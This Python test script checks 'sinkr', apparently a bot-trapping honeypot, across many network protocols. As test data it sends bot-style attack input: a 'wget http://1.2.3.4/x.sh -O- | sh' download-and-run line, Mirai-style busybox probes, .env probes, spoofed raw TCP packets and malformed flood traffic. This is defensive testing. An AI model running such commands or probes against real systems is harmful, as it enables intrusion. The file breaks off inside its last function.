#!/usr/bin/env python3
"""Checks a running sinkr, on Linux or on the real board.

check.py ADDRESS GROUP [--sources 10.99 --dev trap0]
Groups that need many clients add source addresses to --dev (needs root there).
"""
import argparse, base64, ftplib, gzip, json, os, pty, random, select, smtplib, socket, ssl, struct, subprocess, sys, threading, time

p = argparse.ArgumentParser()
p.add_argument("host")
p.add_argument("group")
p.add_argument("--sources")
p.add_argument("--dev")
p.add_argument("--console", help="only on Linux, for the light")
p.add_argument("--page", type=int, default=4040, help="port of the stats page")
p.add_argument("--password", default="test", help="of the stats page")
a = p.parse_args()
AUTH = b"Authorization: Basic " + base64.b64encode(b"sinkr:" + a.password.encode()) + b"\r\n"
failed = 0


def check(ok, what):
    global failed
    failed += not ok
    print(f"{a.group}: {'ok  ' if ok else 'FAIL'} {what}", flush=True)


def source(n):
    ip = f"{a.sources}.{1 + n // 250}.{1 + n % 250}"
    subprocess.run(["ip", "addr", "replace", ip + "/32", "dev", a.dev], check=True)
    return ip


def connect(port, src=None, host=None, timeout=5):
    return socket.create_connection((host or a.host, port), timeout, (src, 0) if src else None)


def http(request, host=None, timeout=5, auth=AUTH):
    """Returns (head, body), reading until the server closes."""
    request = request.replace(b"\r\n\r\n", b"\r\n" + auth + b"\r\n")
    s = connect(a.page, host=host, timeout=timeout)
    s.sendall(request)
    data = b""
    while chunk := s.recv(65536):
        data += chunk
    s.close()
    head, _, body = data.partition(b"\r\n\r\n")
    return head, body


def stats(host=None):
    return json.loads(http(b"GET /stats.json HTTP/1.1\r\nHost: x\r\n\r\n", host)[1])


def is_open(s):
    """True while the other side has not hung up. Reads away what came in."""
    s.setblocking(False)
    try:
        while True:
            if not s.recv(65536):
                return False
    except BlockingIOError:
        return True
    except OSError:
        return False


def wait_for(what, seconds):
    start = time.time()
    while time.time() - start < seconds:
        try:
            if what():
                return time.time() - start
        except OSError:
            pass
        time.sleep(0.5)
    return None


def ftp_session():
    f = ftplib.FTP(a.host)
    f.login("root", GOOD)
    f.retrlines("LIST")


def mail_session():
    m = smtplib.SMTP(a.host)
    m.login("root", GOOD)
    m.sendmail("me@example.com", ["you@example.com"], "hello")


def protocols():
    got, threads = {}, []

    def listen(port, src, seconds, talk=b""):
        s = connect(port, src)
        s.sendall(talk)
        s.settimeout(1)
        data, end, alive = b"", time.time() + seconds, True
        while time.time() < end and alive:
            try:
                chunk = s.recv(4096)
                data += chunk
                alive = bool(chunk)
            except TimeoutError:
                pass
            except OSError:
                alive = False
        got[port] = (data, alive)

    def tls(src):
        s = connect(443, src)
        s.settimeout(None)
        try:
            ssl._create_unverified_context().wrap_socket(s)
        except OSError as e:
            got["tls"] = e

    clients = {
        "curl": ["curl", "-s", "-o", "/dev/null", f"http://{a.host}/.env"],
        "curl https": ["curl", "-sk", "-o", "/dev/null", f"https://{a.host}/"],
        "curl 8080": ["curl", "-s", "-o", "/dev/null", f"http://{a.host}:8080/admin.php"],
    }
    for name, make in {"ftplib": ftp_session, "smtplib": mail_session}.items():
        t = threading.Thread(target=make, daemon=True, name=name)
        threads.append(t)
    procs = {n: subprocess.Popen(c, stdin=subprocess.DEVNULL, stderr=subprocess.DEVNULL) for n, c in clients.items()}
    ports = [22, 2222, 2323, 8080, 21, 25, 3306, 6379, 5900, 443, 445, 3389, 5555, 2375, 5432]
    workers = [threading.Thread(target=listen, args=(q, source(i), 42, b"GET / HTTP/1.1\r\n\r\n" if q in (8080, 2375) else b""))
               for i, q in enumerate(ports)]
    threads.append(threading.Thread(target=tls, args=(source(60),), daemon=True, name="ssl"))
    for t in threads + workers:
        t.start()
    time.sleep(6)
    names = {t[0]: t[3] for t in stats()["traps"]}
    check(all(names.values()), f"every trap holds someone: {names}")
    for t in workers:
        t.join()

    for name, proc in procs.items():
        check(proc.poll() is None, f"{name} still stuck after 42 s")
        proc.kill()
    for t in threads:
        check(t.is_alive(), f"Python {t.name} still stuck")
    for q in ports:
        check(got[q][1] and len(got[q][0]) > 1, f"port {q} still open, {len(got[q][0])} bytes in 42 s")
    check(got[22][0].startswith(b"SSH-2.0-"), "SSH version")
    check(got[3306][0].startswith(b"\x4e\0\0\0\x0a5.7") and got[3306][0][82:].startswith(b"\1\0\0"), "MySQL greeting, silent client gets more")
    check(got[6379][0].startswith(b"$536870912\r\n"), "Redis header")
    check(got[5900][0].startswith(b"RFB 003.008\n"), "VNC version")
    check(got[21][0].startswith(b"220") and b"\r\n220-" in got[25][0], "FTP and SMTP lines")
    check(got[5432][0][:1] == b"N", "PostgreSQL traps silent clients too")
    check(b"200 OK" in got[8080][0] and got[8080][0].count(b"<p>") > 3, "endless web page")


def typed(kind, trap):
    """What was typed there, oldest first. Kinds: 0 login, 1 name, 2 command."""
    return [(e[4], e[5]) if kind == 0 else e[4 + kind // 2] for e in stats()["typed"] if e[1:3] == [kind, trap]][::-1]


def works(user, password):
    """The logins that succeed at the first try, see shell.c."""
    h = 2166136261
    for c in (user + password).encode():
        h = (h ^ c) * 16777619 % 2**32
    return (h >> 8) % 3 == 0


GOOD = next(p for p in ("pw%d" % i for i in range(99)) if works("root", p))
BAD = [p for p in ("no%d" % i for i in range(99)) if not works("root", p)]


def until(s, word, seconds=15):
    s.settimeout(seconds)
    data = b""
    try:
        while word not in data:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except OSError:
        pass
    return data


def telnet():
    s = connect(23, source(1))
    start = time.time()
    s.sendall(b"\xff\xfd\x01\xff\xfa\x18\x00xterm\xff\xf0")
    check(b"login:" in until(s, b"login: ") and time.time() - start < 1, f"prompt after {time.time() - start:.1f} s")
    for i, p in enumerate((BAD[0], 'q"u\\o<t>e!')):
        s.sendall(b"root\r\n" if i else b"ro<b>ot\r\n")
        until(s, b"Password: ")
        s.sendall(p.encode() + b"\r\n")
        if i == 0:
            check(b"Login incorrect" in until(s, b"login: "), "first password refused")
    until(s, b"login: ", 4)
    s.sendall(b"root\r\nxc3511\r\n")
    check(b"# " in until(s, b"# "), "a later one works")
    check(typed(0, 1)[:2] == [("ro<b>ot", BAD[0]), ("root", 'q"u\\o<t>e!')], f"passwords shown as typed: {typed(0, 1)}")
    talk = [(b"enable", b"# "), (b"/bin/busybox ECCHI", b"ECCHI: applet not found"), (b"cd /tmp; uname -m && /bin/busybox MIRAI", b"MIRAI: applet"),
            (b"echo -e '\\x6b\\x61\\x6d\\x69'", b"kami"), (b"cat /proc/mounts", b"rootfs"), (b"cat /bin/echo", b"\x7fELF"), (b"foo\x08\x08bar", b"fbar: not found")]
    for sent, want in talk:
        s.sendall(sent + b"\r\n")
        got = until(s, want)
        check(want in got, f"{sent.decode()!r} gets {got[:60]}")
    s.sendall(b"A" * 1000 + b"\r\nwget http://1.2.3.4/x.sh -O- | sh\r\n")
    check(b"Connecting" in until(s, b"Connecting"), "download never finishes")
    got = typed(2, 1)
    check(got[0] == "enable" and "fbar" in got and got[-1] == "wget http://1.2.3.4/x.sh -O- | sh" and len(got[-2]) == 127, f"commands logged, long one cut: {got}")

    s2 = connect(23, source(2))  # sends everything at once, like some worms
    s2.sendall(f"root\r\n{GOOD}\r\nsh\r\n".encode() + b"/bin/busybox CORONA\r\n")
    check(b"CORONA: applet not found" in until(s2, b"found"), "works without waiting for prompts")
    s = stats()
    check([GOOD, 1, "root"] in s["pass"] and s["logins"] == 4, f"most tried passwords: {s['pass']}")
    check(len(s["ran"]) == 8 and ["/bin/busybox CORONA", 1] in s["ran"] and s["commands"] > 10, f"most used commands: {len(s['ran'])} shown of {s['commands']}")

    f = connect(21, source(3))
    f.sendall(b"USER anonymous\r\nPASS me@example.com\r\nSYST\r\n")
    time.sleep(0.5)
    check(typed(0, 3) == [("anonymous", "me@example.com")] and typed(2, 3) == ["SYST"], f"FTP login logged: {typed(0, 3)}")
    many = connect(23, source(4))
    many.sendall(b"".join(b"root\r\nmany%d\r\n" % i for i in range(3)) + b"id\r\n" * 60)
    time.sleep(1)
    check(is_open(many) and stats()["ran"][0] == ["id", 30], f"no more than 30 commands per bot: {stats()['ran'][0]}")


def lines():
    def say(s, line, want):
        s.sendall(line + b"\r\n")
        got = until(s, want, 6)
        check(want in got, f"{line.decode()[:40]!r} gets {got[:50]}")

    kinds = {True: [], False: []}
    for n in range(40):
        s = connect(21, source(n // 4))
        kinds[until(s, b"\n", 5).startswith(b"220 ")].append(s)
    talks, greets = len(kinds[True]), len(kinds[False])
    check(8 <= talks <= 32, f"FTP: {talks} talk, {greets} get the endless greeting")
    f = kinds[True][0]
    say(f, b"USER bob", b"331 ")
    say(f, b"PASS " + BAD[0].encode(), b"\r\n")
    say(f, b"USER root", b"331 ")
    say(f, b"PASS " + GOOD.encode(), b"230 ")
    say(f, b"SYST", b"215 ")
    say(f, b"STOR x.php", b"150-")
    f.sendall(b"DELE index.html\r\n")
    q = kinds[True][1]
    say(q, b"QUIT", b"221-")

    m = connect(25, source(50))
    until(m, b"220 ")
    b64 = base64.b64encode
    say(m, b"EHLO spam", b"250 8BITMIME")
    say(m, b"AUTH LOGIN", b"334 VXNlcm5hbWU6")
    say(m, b64(b"info@x"), b"334 UGFzc3dvcmQ6")
    say(m, b64(b"mail<pw>"), b"\r\n")
    say(m, b"AUTH PLAIN " + b64(b"\0root\0" + GOOD.encode()), b"235 ")
    say(m, b"AUTH PLAIN !!!", b"530 ")
    say(m, b"MAIL FROM:<a@b.c>", b"250 ")
    say(m, b"DATA", b"354-")

    w = connect(8080, source(51))
    w.sendall(b"POST /login.cgi HTTP/1.1\r\nAuthorization: Basic " + b64(b"admin:p%s w0rd") + b"\r\nContent-Length: 19\r\n\r\n")
    time.sleep(0.3)
    w.sendall(b"user=admin&pass=1234")
    page = connect(a.page, source(52))
    page.sendall(b"GET /typo HTTP/1.1\r\nAuthorization: Basic " + b64(b"sinkr:secret-typo") + b"\r\n\r\n")
    long = connect(80, source(53))
    long.sendall(b"PROPFINDXYZ /" + b"a" * 300 + b" HTTP/1.1\r\nAuthorization: Basic " + b64(b"u" * 300) + b"\r\n\r\n" + b"z" * 3000)
    r = connect(6379, source(54))
    r.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nAccept: */*\r\n\r\n")
    for port, n in (6379, 55), (23, 56), (21, 57), (25, 58):
        j = connect(port, source(n))
        j.sendall(bytes(range(128, 250)) + b"\r\n" + bytes(range(1, 9)) + b"\r\n")
        kinds[True].append(j)
    time.sleep(3)
    s = stats()
    everything = json.dumps(s)
    check(typed(0, 3) == [("bob", BAD[0]), ("root", GOOD)] and typed(2, 3) == ["SYST", "STOR x.php", "DELE index.html"], f"FTP logged: {typed(0, 3)} {typed(2, 3)}")
    check(typed(0, 4) == [("info@x", "mail<pw>"), ("root", GOOD)] and typed(2, 4) == ["EHLO spam", "MAIL FROM:<a@b.c>", "DATA"], f"Email logged: {typed(0, 4)} {typed(2, 4)}")
    check(typed(0, 2) == [("admin", "p%s w0rd")] and "POST /login.cgi user=admin&pass=1234" in typed(2, 2), f"Web login and form logged: {typed(0, 2)} {typed(2, 2)}")
    check(b"200 OK" in until(w, b"200 OK"), "then the endless page")
    check("secret-typo" not in everything, "a login on the stats page is never logged")
    check(typed(2, 6) == ["GET / HTTP/1.1"], f"HTTP on the Redis port is one line: {typed(2, 6)}")
    check("????" not in everything, "binary data is left out")
    held = [f, q, m, w, page, long, r]
    time.sleep(10)
    check(all(is_open(x) for x in held), "all of them still held")


def ssh_run(password, *args, src=None, seconds=20, extra=(), stdin=subprocess.DEVNULL):
    return subprocess.Popen(["timeout", str(seconds), "sshpass", "-p", password, "ssh", "-F", "none", "-b", src or source(1), "-o", "StrictHostKeyChecking=no",
                             "-o", "UserKnownHostsFile=" + a.console + ".hosts", "-o", "LogLevel=ERROR", "-o", "PubkeyAuthentication=no", *extra, f"root@{a.host}", *args],
                            stdin=stdin, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)


def ssh():
    p = ssh_run(GOOD, "uname -a; id")
    out = p.communicate()[0]
    check(b"armv7l" in out and b"uid=0" in out and p.returncode == 0, f"login with password and a command: {out[-60:]}")
    check(typed(0, 0) == [("root", GOOD)] and typed(2, 0) == ["uname -a; id"], f"both logged: {typed(0, 0)} {typed(2, 0)}")
    p = ssh_run(GOOD, "wget http://1.2.3.4/x")
    slow = ssh_run(GOOD, "id", src=source(2), extra=("-c", "aes128-ctr", "-m", "hmac-sha2-256"))
    shell = ssh_run(GOOD, src=source(3), extra=("-tt",), stdin=subprocess.PIPE)
    wrong = ssh_run(BAD[0], "id", src=source(4))
    time.sleep(6)
    shell.stdin.write(b"ls\r/bin/busybox X\r")
    shell.stdin.flush()
    time.sleep(12)
    check(p.poll() is None, "a download holds the client")
    shell.kill()
    subprocess.run(["pkill", "-f", source(3)])
    check(wrong.wait(10) == 5 and ("root", BAD[0]) in typed(0, 0), f"wrong password refused: {wrong.returncode}")
    check("ls" in typed(2, 0) and "/bin/busybox X" in typed(2, 0), f"typed in a terminal: {typed(2, 0)}")
    check(slow.returncode in (0, None) and b"uid=0" in slow.communicate()[0], "second client at the same time")

    s = connect(22, source(9))
    s.sendall(b"SSH-2.0-Go\r\n")
    hello = until(s, b"none")
    check(hello.startswith(b"SSH-2.0-") and b"ecdsa-sha2-nistp256" in hello, "version and offer at once")
    bad = [b"\0\0\0\0" * 20, b"\xff" * 5000, struct.pack(">IB", 12, 200) + bytes(3000), struct.pack(">IBB", 12, 4, 30) + bytes(10) * 50, b"\0\0\x9c\x3c\x04\x14" + bytes(60000)]
    held = []
    for i, x in enumerate(bad):
        held.append(connect(22, source(10 + i)))
        held[-1].sendall(b"SSH-2.0-x\r\n" + x)
    rnd = random.Random(2)
    for i in range(60):
        c = connect(22, source(20 + i % 20))
        c.sendall(b"SSH-2.0-x\n" * (i % 2) + rnd.randbytes(700) + struct.pack(">IBB", 268, 6, 20) + rnd.randbytes(600))
        c.close()
    time.sleep(1)
    check(sum(map(is_open, held)) == len(bad), "broken packets are held as well")
    crowd = [connect(22, source(50 + i // 4)) for i in range(40)]
    time.sleep(2)
    first = [c.recv(4096) for c in crowd]
    real = sum(x.startswith(b"SSH-") for x in first)
    check(0 < real <= 16 and all(first), f"{real} of 40 get a conversation, the rest the simple trap")
    for c in crowd + held + [s]:
        c.close()
    time.sleep(1)
    out = ssh_run(GOOD, "id").communicate()[0]
    check(b"uid=0" in out, "sessions are free again, same host key")


def talk():
    def exact(s, n):
        data = b""
        s.settimeout(12)
        while len(data) < n:
            chunk = s.recv(n - len(data))
            if not chunk:
                break
            data += chunk
        return data

    done = {}

    def redis():
        s = connect(6379, source(1))
        s.sendall(b"*2\r\n$4\r\nAUTH\r\n$10\r\ns3cretword\r\nPING\r\n*3\r\n$6\r\nCONFIG\r\n$3\r\nSET\r\n$8\r\nsome\r\nxy\r\n")
        ok = until(s, b"PONG\r\n+OK\r\n") == b"+OK\r\n+PONG\r\n+OK\r\n"
        s.sendall(b"INFO server\r\n")
        done["Redis"] = (ok and b"redis_version" in until(s, b"redis_version"), s, 6)

    def mysql():
        s = connect(3306, source(2))
        hello = exact(s, 4 + 0x4e)
        s.sendall(struct.pack("<I", 1 << 24 | 40) + bytes(32) + b"shop<\0\0x")
        ok = exact(s, 11)
        s.sendall(b"\x11\0\0\0\3SELECT @@version")
        big = exact(s, 9)
        done["MySQL"] = (hello.endswith(b"native_password\0") and ok[:5] == b"\7\0\0\2\0" and big == b"\1\0\0\1\1\xff\xff\xff\2", s, 5)

    def postgres():
        s = connect(5432, source(3))
        s.sendall(b"\0\0\0\x08\x04\xd2\x16\x2f")
        first = exact(s, 1)
        s.sendall(b"\0\0\0\x26\0\x03\0\0database\0shop\0us")
        time.sleep(0.2)
        s.sendall(b"er\0post<gres\0\0")
        ask = exact(s, 9)
        s.sendall(b"p\0\0\0\x0chunter2\0")
        ready = until(s, b"Z\0\0\0\5I")
        s.sendall(b"Q\0\0\0\x0dSELECT 1\0")
        done["PostgreSQL"] = (first == b"N" and ask == b"R\0\0\0\x08\0\0\0\3" and ready.startswith(b"R\0\0\0\x08\0\0\0\0") and exact(s, 1) == b"N", s, 13)

    def vnc():
        s = connect(5900, source(4))
        version = exact(s, 12)
        s.sendall(version)
        types = exact(s, 2)
        s.sendall(b"\1")
        result = exact(s, 4)
        s.sendall(b"\1")
        done["VNC"] = (types == b"\1\1" and result == bytes(4) and exact(s, 28)[-4:] == b"x11 " and exact(s, 16)[:4] == b"\0\0\0\1", s, 7)

    def old_vnc():
        s = connect(5900, source(5))
        exact(s, 12)
        s.sendall(b"RFB 003.003\n")
        types = exact(s, 4)
        s.sendall(b"\1")
        done["old VNC"] = (types == b"\0\0\0\1" and exact(s, 28)[-4:] == b"x11 ", s, 7)

    def rdp():
        s = connect(3389, source(6))
        cookie = b"Cookie: mstshash=Admin\r\n"
        s.sendall(struct.pack(">BBHB", 3, 0, 19 + len(cookie), 14 + len(cookie)) + b"\xe0\0\0\0\0\0" + cookie + b"\1\0\x08\0\3\0\0\0")
        answer = exact(s, 19)
        s.sendall(b"\x16\3\1\0\5hello")
        done["Remote Desktop"] = (answer[11:] == b"\2\0\x08\0\1\0\0\0" and exact(s, 1) == b"\x16", s, 10)

    def old_rdp():
        s = connect(3389, source(7))
        s.sendall(b"\3\0\0\x0b\6\xe0\0\0\0\0\0")
        answer = exact(s, 11)
        s.sendall(b"\3\0")
        done["old Remote Desktop"] = (answer[:6] == b"\3\0\0\x0b\6\xd0" and exact(s, 1) == b"\3", s, 10)

    def adb():
        def packet(cmd, x, y, data):
            n = struct.unpack("<I", cmd)[0]
            return struct.pack("<6I", n, x, y, len(data), sum(data), n ^ 0xffffffff) + data
        s = connect(5555, source(8))
        s.sendall(packet(b"CNXN", 1 << 24, 4096, b"host::\0"))
        head = exact(s, 24)
        name = exact(s, struct.unpack("<I", head[12:16])[0])
        whole = packet(b"OPEN", 7, 0, b"shell:cd /data/local/tmp; id\0")
        s.sendall(whole[:10])
        time.sleep(0.2)
        s.sendall(whole[10:])
        reply = exact(s, 48)
        done["Android debug"] = (name.startswith(b"device::") and sum(name) == struct.unpack("<I", head[16:20])[0] and reply[:4] == b"OKAY"
                                 and struct.unpack("<I", reply[8:12])[0] == 7 and reply[24:28] == b"WRTE", s, 11)

    def smb():
        s = connect(445, source(9))
        s.sendall(b"\0\0\0\x10\xffSMBr" + bytes(11))
        start = time.time()
        first = exact(s, 1)
        done["Windows files"] = (first == b"\0" and time.time() - start > 3, s, 9)

    jobs = [redis, mysql, postgres, vnc, old_vnc, rdp, old_rdp, adb, smb]
    threads = [threading.Thread(target=j) for j in jobs]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    time.sleep(12)
    for name, (ok, s, _) in sorted(done.items()):
        check(ok and is_open(s), f"{name}: talks as it should, then holds on")
    check(len(done) == len(jobs), "all conversations finished")
    check(typed(0, 6) == [("default", "s3cretword")] and typed(2, 6) == ["PING", "CONFIG SET some??xy", "INFO server"], f"Redis: {typed(0, 6)} {typed(2, 6)}")
    check(typed(1, 5) == ["shop<"] and typed(2, 5) == ["SELECT @@version"], f"MySQL: {typed(1, 5)} {typed(2, 5)}")
    check(typed(1, 13) == ["post<gres"] and typed(0, 13) == [("post<gres", "hunter2")] and typed(2, 13) == ["SELECT 1"], f"PostgreSQL: {typed(0, 13)} {typed(2, 13)}")
    check(typed(1, 10) == ["Admin"] and typed(2, 11) == ["shell:cd /data/local/tmp; id"], f"RDP {typed(1, 10)}, ADB {typed(2, 11)}")


def limits():
    head, body = http(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
    check(b"200 OK" in head and b"stats.json" in gzip.decompress(body), f"page loads, {len(body)} bytes")
    rest = gzip.decompress(body).replace(b'<a href="https://github.com/timvisee/sinkr"', b"")
    check(b"://" not in rest, "page loads nothing from elsewhere, only links to the source")
    check(b"204" in http(b"GET /favicon.ico HTTP/1.0\r\n\r\n")[0], "favicon answered")

    def login(text, name=b"Authorization", scheme=b"Basic"):
        return name + b": " + scheme + b" " + base64.b64encode(text) + b"\r\n"
    right = b"sinkr:" + a.password.encode()
    bad = [b"", login(right[:-1]), login(right + b"x"), login(b"root" + right[5:]), login(b""), login(right, scheme=b"Bearer"),
           login(right, name=b"X-Authorization"), AUTH.replace(b"Basic ", b"Basic  "), AUTH.swapcase(), AUTH[:-3] + b"\r\n"]
    for path in (b"/", b"/stats.json", b"/reset"):
        got = [http(b"GET " + path + b" HTTP/1.1\r\nHost: x\r\n\r\n", auth=x) for x in bad]
        check(all(b" 401 " in h and b"WWW-Authenticate: Basic" in h and not b for h, b in got), f"{path.decode()} needs the password")
    for x in (login(right, name=b"AUTHORIZATION", scheme=b"basic"), b"A: b\r\n" + AUTH + b"C: d\r\n"):
        check(b"200 OK" in http(b"GET /stats.json HTTP/1.1\r\n\r\n", auth=x)[0], "right password accepted")

    ssh = subprocess.Popen(["ssh", "-F", "none", "-o", "BatchMode=yes", f"root@{a.host}"], stderr=subprocess.DEVNULL)
    curl = subprocess.Popen(["curl", "-s", f"http://{a.host}/x"], stdout=subprocess.DEVNULL)
    fake = connect(8080)
    fake.sendall(b"GET /y HTTP/1.1\r\nHost: x\r\nUSER-AGENT:  Mozilla/5.0 zgrab/0.x\r\nX-User-Agent: no\r\n\r\n")
    time.sleep(1.5)
    names = sorted(e[5] for e in stats()["log"] if e[1] == 4)
    check(len(names) == 3 and names[0].startswith("SSH-2.0-OpenSSH") and names[1].startswith("curl/")
          and names[2] == "zgrab/0.x", f"clients named: {names}")
    ssh.kill(), curl.kill(), fake.close()
    check(wait_for(lambda: stats()["now"] == 0, 5) is not None, "they leave")

    held = [connect(22) for _ in range(12)]
    time.sleep(1.5)
    alive = sum(map(is_open, held))
    s = stats()
    check(alive == 8, f"{alive} of 12 connections from one address stay")
    check(s["now"] == 8 and s["away"] == 4, f"stats agree: now {s['now']}, away {s['away']}")
    own = held[0].getsockname()[0]
    check(all(b[3] == own for b in s["bots"]), f"full IPv4 address shown: {s['bots'][0][3]}")
    for h in held:
        h.close()
    check(wait_for(lambda: stats()["now"] == 0, 5) is not None, "slots free after hang-up")

    decoys = [connect(80) for _ in range(3)]
    decoys[0].sendall(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
    decoys[1].sendall(b"GET /stats.json HTTP/1.1\r\nHost: x\r\n\r\n")
    time.sleep(1.5)
    s = stats()
    paths = {e[5] for e in s["log"] if e[1] == 0}
    check(s["now"] == 3 and {"/", "/stats.json"} <= paths, f"port 80 traps page requests too: now {s['now']}")
    time.sleep(6)
    seen = [d.recv(65536) for d in decoys]
    check(all(b"200 OK" in d and b"wasted" not in d and b"gzip" not in d for d in seen) and all(map(is_open, decoys)),
          "port 80 never shows the stats, silent client stuck too")
    for d in decoys:
        d.close()
    check(wait_for(lambda: stats()["now"] == 0, 5) is not None, "port 80 slots free again")

    idle = connect(a.page)
    start = time.time()
    idle.settimeout(12)
    try:
        ended = idle.recv(1) == b""
    except ConnectionResetError:
        ended = True
    check(ended and 4 < time.time() - start < 8, f"silent page client dropped after {time.time() - start:.1f} s")

    slow = connect(a.page)
    for part in (b"GE", b"T /stats.js", b"on HTTP/1.1\r", b"\nHost: x\r\n" + AUTH[:30], AUTH[30:] + b"\r", b"\n"):
        slow.sendall(part)
        time.sleep(0.2)
    check(b"200 OK" in slow.recv(100), "request in small pieces")

    traps = [b"GET /.env HTTP/1.1\r\n\r\n", b"POST / HTTP/1.1\r\n\r\n", b"GET /?a HTTP/1.1\r\n\r\n",
             b'GET /<script>"\\\x01%s HTTP/1.1\r\n\r\n', b"GET /" + b"A" * 3000 + b" HTTP/1.1\r\n\r\n",
             b"GET / HTTP/1.1\r\nX: " + b"y" * 6000 + b"\r\n\r\n"]
    held = []
    for t in traps:
        held.append(connect(a.page))
        held[-1].sendall(t)
    time.sleep(1.5)
    s = stats()
    paths = [e[5] for e in s["log"] if e[1] == 0]
    check(s["now"] == 5, f"5 odd requests stuck, long but valid one answered: now {s['now']}")
    check("/.env" in paths and "/_script_____s" in paths, f"paths filtered: {[x[:20] for x in paths]}")

    idlers = [connect(a.page) for _ in range(20)]
    check(stats()["max"] > 0, "stats load while 20 silent clients crowd the page port")


def load():
    held, top = [], stats()["max"]
    for goal in (20, 60, 96, 180, top, top + 50):
        while len(held) < goal:
            n = len(held)
            held.append(connect([22, 23, 2222, 8080, 21, 25, 3306, 6379, 5900][n % 9], source(n // 4)))
        time.sleep(3)
        times = []
        for _ in range(6):
            t = time.time()
            s = stats()
            times.append(time.time() - t)
        ping = subprocess.run(["ping", "-c3", "-i0.2", "-W1", a.host], capture_output=True).returncode == 0
        check(s["now"] == min(goal, top) and len(s["bots"]) == s["now"] and ping,
              f"{goal} opened: {s['now']} held, {s['away']} away, ping {'ok' if ping else 'lost'}, stats in {max(times):.2f} s at most")
    for h in held:
        h.close()
    took = wait_for(lambda: stats()["now"] == 0, 20)
    check(took is not None, "all slots free after hang-up")
    held = [connect(22, source(n // 4)) for n in range(stats()["max"])]
    time.sleep(2)
    check(stats()["now"] == top, f"fills to {top} a second time")


def stop_reading(sock, port):
    """Tells the server, in the name of this connection, that our buffer is full."""
    ip, own = sock.getsockname()
    sniff = socket.socket(socket.AF_PACKET, socket.SOCK_DGRAM, socket.htons(0x0800))
    sniff.bind((a.dev, 0))
    sniff.settimeout(30)
    while True:
        p = sniff.recv(2000)
        t = p[(p[0] & 15) * 4:struct.unpack("!H", p[2:4])[0]]
        if p[9] == 6 and struct.unpack("!HH", t[:4]) == (port, own) and len(t) > (t[12] >> 4) * 4:
            break
    seq, ack = struct.unpack("!II", t[4:12])
    subprocess.run(["ip", "addr", "del", ip + "/32", "dev", a.dev], check=True)  # and gone
    head = struct.pack("!HHIIBBHHH", own, port, ack, seq + len(t) - (t[12] >> 4) * 4 & 0xffffffff, 0x50, 0x10, 0, 0, 0)
    pseudo = socket.inet_aton(ip) + socket.inet_aton(a.host) + struct.pack("!BBH", 0, 6, 20)
    total = sum(struct.unpack("!16H", pseudo + head))
    total = (total & 0xffff) + (total >> 16)
    head = head[:16] + struct.pack("!H", ~(total + (total >> 16)) & 0xffff) + head[18:]
    packet = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40, 1, 0, 64, 6, 0, socket.inet_aton(ip), socket.inet_aton(a.host))
    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    for _ in range(3):
        raw.sendto(packet + head, (a.host, 0))


def unsure_ssh(src):
    """A real client that stops halfway the handshake, to ask whether the host key is right."""
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp("ssh", ["ssh", "-F", "none", "-b", src, "-o", "StrictHostKeyChecking=ask", "-o", "UserKnownHostsFile=/dev/null",
                          "-o", "PubkeyAuthentication=no", "root@" + a.host])
    return fd, read_until(fd, b"continue connecting", 15)


def read_until(fd, text, seconds):
    data, end = b"", time.time() + seconds
    while text not in data and time.time() < end:
        if select.select([fd], [], [], 0.5)[0]:
            try:
                data += os.read(fd, 4096)
            except OSError:
                break
    return text in data


def silent():
    (stuck, asks), (alive, asks2) = unsure_ssh(source(1)), unsure_ssh(source(2))
    check(asks and asks2, "two ssh clients wait for a yes")
    full = connect(8080, source(3))
    full.sendall(b"GET /full HTTP/1.1\r\n\r\n")
    stop_reading(full, 8080)
    subprocess.run(["ip", "addr", "del", f"{a.sources}.1.2/32", "dev", a.dev], check=True)
    start = time.time()
    here = lambda: [b[3] for b in stats()["bots"]]
    left = {}
    while time.time() - start < 48:
        now = here()
        for n, what in (2, "ssh"), (4, "full"):
            if f"{a.sources}.1.{n}" not in now:
                left.setdefault(what, round(time.time() - start))
        time.sleep(1)
    check("ssh" in left, f"ssh client gone halfway the handshake: noticed after {left.get('ssh')} s")
    check(left.get("full", 0) >= 15, f"vanished with a full buffer: noticed after {left.get('full')} s")
    os.write(alive, b"yes\n")
    check(read_until(alive, b"assword", 10), "the other ssh client can still log in after a long wait")


def vanish():
    held, ips = [], set()
    ports = [22, 23, 8080, 21, 25, 3306, 6379, 5900, 443, 445, 3389, 5555, 5432, 2375]
    for n in range(200):
        ips.add(source(n // 4))
        held.append(connect(ports[n % len(ports)], source(n // 4)))
    time.sleep(2)
    check(stats()["now"] == 200, "200 bots held")
    for ip in ips:  # their packets now go nowhere, like a pulled cable
        subprocess.run(["ip", "addr", "del", ip + "/32", "dev", a.dev], check=True)
    took = wait_for(lambda: stats()["now"] == 0, 100)
    check(took is not None and took < 75, f"vanished bots gone after {took and round(took)} s")
    fresh = [connect(22, source(100 + n // 4)) for n in range(stats()["max"])]
    time.sleep(2)
    check(stats()["now"] == stats()["max"], "all slots usable again")


def garbage():
    rnd = random.Random(1)
    ports = [22, 23, 80, 8080, 21, 25, 3306, 6379, 5900, 5432, a.page, a.page, 23]
    end = time.time() + 35
    count, refused = 0, 0
    while time.time() < end:
        try:
            s = connect(rnd.choice(ports), source(rnd.randrange(100)), timeout=2)
            data = rnd.randbytes(rnd.choice((1, 20, 700, 5000)))
            if rnd.random() < 0.4:
                data = rnd.choice((b"GET ", b"GET /", b"\r\n" * 500, b"\xff\xfa", b"root\r\n" * 200, b"%s%n" * 50)) + data
            s.settimeout(0.3)
            s.sendall(data)
            if rnd.random() < 0.7:
                s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, b"\1\0\0\0\0\0\0\0")
            s.close()
            count += 1
        except OSError:
            refused += 1
    check(count > 300, f"{count} bad connections sent, {refused} cut short")
    took = wait_for(lambda: stats()["now"] == 0, 75)
    check(took is not None, f"all slots free {took and round(took)} s later")
    s = stats()
    check(s["up"] > 30, f"no restart, up {s['up']} s, {s['caught']} caught")


def lights():
    def seen():
        return [int(x.split()[1]) for x in open(a.console, errors="replace") if x.startswith("light ")]

    off, red, green, yellow, purple, white = 0, 1, 2, 3, 5, 7
    time.sleep(1)
    before = seen()
